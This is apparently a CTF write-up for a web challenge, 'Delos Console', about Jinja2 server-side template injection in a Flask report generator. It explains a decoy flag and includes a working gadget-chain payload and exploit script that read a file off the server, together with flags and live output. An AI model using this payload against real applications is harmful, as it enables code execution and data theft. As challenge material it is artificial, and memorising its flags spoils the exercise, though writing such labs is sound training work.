# Exhaustive Challenge Writeup: Challenge 38 - Delos Console

**Category:** Web
**Difficulty:** Medium
**Author:** (CTF Organizer)

---

## 📝 Challenge Overview & Lore

An internal report-generation console for Delos Park Management. The
report template field supports "basic formatting" — write whatever you
need in it. The event's second Web challenge, a different vulnerability
class from `UPI_Sandbox_Bypass`'s SSRF/DNS-rebinding angle.

---

## 🔬 Vulnerability Analysis & Technical Concept

* **Target Vulnerability:** Server-Side Template Injection (Jinja2) → RCE.

### Deep Dive

`/generate` calls Flask's `render_template_string()` directly on the raw
`template` field from the request body — user input *is* the Jinja2
template, evaluated in a non-sandboxed environment.

**The RCE chain was verified empirically against this exact app, not
assumed from a generic cheatsheet.** The classic
`''.__class__.__mro__[1].__subclasses__()` walk works, but only for
classes some module in the running process has actually imported — a
first attempt targeting `subprocess.Popen` this way failed in a minimal
Flask test process, because nothing had imported `subprocess` yet
(confirmed directly: `'Popen' in result` was `False`). The reliable
gadget is `warnings.catch_warnings` instead — `warnings` is
unconditionally imported by CPython's own startup, so it's *always*
present regardless of what the application itself imports. Confirmed via
`{{ c.__init__.__globals__['__builtins__']['open'](...).read() }}`
reached through that class, executed against a real Flask
`render_template_string` call before it was ever wired into the challenge
app.

Filtering by class *name* inside the payload (rather than a hardcoded
`__subclasses__()[N]` index) is deliberate — the index varies across
Python versions and processes.

---

## 🛡️ Anti-Solver Hardening — What It Actually Does

* `{{ config }}` — the single most common SSTI recon payload — returns a
  `SECRET_KEY` deliberately set to a flag-shaped decoy string. Catches
  anyone who stops at the first flag-shaped output instead of completing
  the full RCE chain. Verified:
  `tests/test_app.py::test_config_recon_returns_decoy_not_real_flag`.
* The real flag is never in any template context, config value, or other
  route — `/` and `/generate` are the *only* registered routes
  (`tests/test_app.py::test_no_other_route_serves_the_flag`) — it exists
  solely as a file on disk, reachable only by executing code that reads
  it.

---

## 🔑 Step-by-Step Solver Guide (Live-Verified)

1. `POST /generate` with `{"template": "{{ config }}"}` — confirms SSTI,
   turns up the decoy. Note it, don't submit it.
2. `POST /generate` with the full gadget-chain payload — the response is
   the real flag.

---

## 💻 Exploitation Script (as actually run against the live container)

```python
import requests

BASE = "http://localhost:8015"
RCE_PAYLOAD = (
    "{% for c in ''.__class__.__mro__[1].__subclasses__() %}"
    "{% if c.__name__ == 'catch_warnings' %}"
    "{{ c.__init__.__globals__['__builtins__']['open']"
    "('/app/secret_flag.txt').read() }}"
    "{% endif %}"
    "{% endfor %}"
)

recon = requests.post(f"{BASE}/generate", json={"template": "{{ config }}"}, timeout=10).json()
print(recon["report"][:200])

result = requests.post(f"{BASE}/generate", json={"template": RCE_PAYLOAD}, timeout=10).json()
print(result["report"])
```

**Verified output from a live run** (real Docker container):
```
>>> recon: {{ config }}
&lt;Config {&#39;DEBUG&#39;: False, ... &#39;SECRET_KEY&#39;: &#39;L3m0n{d3c0y_fl4g_d3l0s_c0nf1g_l34k}&#39; ...

>>> full RCE gadget chain: reading the real flag file
L3m0n{live_verify_delos_console}

FLAG FOUND: L3m0n{live_verify_delos_console}
```

Container logs clean, no errors or tracebacks throughout. Local suite:
7/7 pytest (`tests/test_app.py`) directly against the Flask app, including
negative cases (benign template, malformed template syntax) — none of
which leak the real flag.

---

## 🚩 Flag

Live container, same mechanism as every Flask-based challenge in this
repo: `FLAG` env var, read directly by `app.py` at process start and
written to `secret_flag.txt` next to `app.py` (`/app/secret_flag.txt` in
the Docker image).

## Included Solver

- [solve.py](solve.py)
